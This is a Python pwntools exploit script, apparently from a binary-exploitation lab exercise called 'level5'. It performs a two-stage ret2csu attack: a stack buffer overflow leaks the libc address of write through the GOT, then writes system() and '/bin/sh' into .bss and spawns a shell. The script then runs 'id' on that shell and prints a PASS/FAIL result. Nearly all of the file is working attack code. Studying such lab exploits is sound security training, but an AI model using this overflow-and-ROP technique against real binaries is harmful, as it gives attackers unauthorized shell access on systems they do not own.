#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, context, log, p64, process

context(arch="amd64", os="linux", log_level="info")

BIN = "/root/lab2/work/level5/level5"
LIBC = "/lib/x86_64-linux-gnu/libc.so.6"

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)

OFFSET = 128 + 8  # buf[128] + saved rbp
CSU_POP = 0x40061A  # pop rbx,rbp,r12,r13,r14,r15 ; ret
CSU_CALL = 0x400600  # mov rdx,r13 ; mov rsi,r14 ; mov edi,r15d ; call [r12+rbx*8]

write_plt = elf.plt["write"]
write_got = elf.got["write"]
read_plt = elf.plt["read"]
read_got = elf.got["read"]
main = elf.symbols["main"]
bss = elf.bss() + 0x200  # 稍微往后挪，避开已用的 bss 数据

log.info(f"write@plt={write_plt:#x} write@got={write_got:#x}")
log.info(f"read@plt ={read_plt:#x}  main={main:#x}  bss={bss:#x}")
log.info(f"CSU_POP={CSU_POP:#x} CSU_CALL={CSU_CALL:#x}")
log.info(f"运行时 libc {LIBC} buildid={libc.buildid.hex() if libc.buildid else 'n/a'}")
log.info(f"  write +{libc.symbols['write']:#x}  system +{libc.symbols['system']:#x}")


def csu_block(func_ptr_loc: int, rdx: int, rsi: int, rdi: int) -> bytes:
    return b"".join(
        [
            p64(CSU_POP),
            p64(0),  # rbx = 0
            p64(1),  # rbp = 1  -> call 之后 rbx=1 与 rbp 相等，只调用一次
            p64(func_ptr_loc),  # r12 = 存放函数指针的地址
            p64(rdx),  # r13 -> rdx
            p64(rsi),  # r14 -> rsi
            p64(rdi),  # r15d -> edi
            p64(CSU_CALL),
            b"\x00" * 0x38,  # 0x400616 的 add rsp,8 与 6 个 pop
        ]
    )


p = process(BIN)
p.recvuntil(b"Hello, World\n")

payload1 = b"A" * OFFSET + csu_block(write_got, 8, write_got, 1) + p64(main)
p.send(payload1)

leak = p.recvn(8)
write_addr = int.from_bytes(leak, "little")
libc_base = write_addr - libc.symbols["write"]
system_addr = libc_base + libc.symbols["system"]
log.success(f"泄漏 write = {write_addr:#x}")
log.success(f"libc base  = {libc_base:#x}")
log.success(f"system     = {system_addr:#x}")

if libc_base & 0xFFF:
    log.warning("libc base 未页对齐，泄漏可能失败")

p.recvuntil(b"Hello, World\n")

payload2 = (
    b"B" * OFFSET
    + csu_block(read_got, 16, bss, 0)
    + csu_block(bss, 0, 0, bss + 8)
    + p64(main)
)
p.send(payload2)
p.send(p64(system_addr) + b"/bin/sh\x00")

p.sendline(b"echo RET2CSU_PWNED_$((6*7))")
p.sendline(b"id")
p.sendline(b"exit")
out = p.recvall(timeout=5)
p.close()

text = out.decode("utf-8", "replace")
print(text)
print(f"阶段1 载荷 {len(payload1)} 字节，阶段2 载荷 {len(payload2)} 字节")
ok = "RET2CSU_PWNED_42" in text
print("\n==== 结论 ====")
print(f"ret2csu 两次调用后拿到 shell : {ok}")
print("RESULT: PASS" if ok else "RESULT: FAIL")
sys.exit(0 if ok else 1)
